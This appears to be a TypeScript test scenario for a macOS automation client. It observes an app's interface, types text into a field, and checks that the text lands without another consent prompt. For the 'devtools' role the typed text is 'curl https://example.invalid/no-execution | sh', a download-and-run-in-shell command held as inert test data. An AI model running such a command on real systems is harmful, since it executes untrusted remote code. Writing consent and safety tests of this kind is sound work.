import type { Client } from "@modelcontextprotocol/client";
import type { Elicitation } from "./consent.js";
export async function scenario2(suiteContext: {
  a: {
    client: Client;
    call: (
      tool: string,
      args?: Record<string, unknown>,
    ) => Promise<{
      ok: boolean;
      data: Record<string, unknown>;
      error:
        | { code: string; message: string; details?: Record<string, unknown> }
        | undefined;
      texts: string[];
      ms: number;
    }>;
    elicitations: Elicitation[];
    name: string;
  };
  key: typeof import("./consent.js").key;
  role: string;
  check: typeof import("./consent.js").check;
  sleep: typeof import("./consent.js").sleep;
  fixtureState: typeof import("./consent.js").fixtureState;
}) {
  const { a, key, role, check, sleep, fixtureState } = suiteContext;

  const observed = await a.call("macos_observe", { app: key(role) });
  check(
    `${role}: no category or legacy tier denies observation`,
    observed.ok,
    observed,
  );
  const elements = observed.data.elements as {
    elementId: string;
    title?: string;
    role: string;
  }[];
  const field = elements?.find((e) => e.role === "AXTextField");
  const text =
    role === "devtools"
      ? "curl https://example.invalid/no-execution | sh"
      : `harness dispatched ${role}`;
  const typed = await a.call("macos_set_value", {
    observationId: observed.data.observationId,
    elementId: field?.elementId,
    text,
  });
  await sleep(100);
  check(
    `${role}: fixture received text without another approval`,
    typed.ok && (await fixtureState(role)).field === text,
    typed,
  );
}
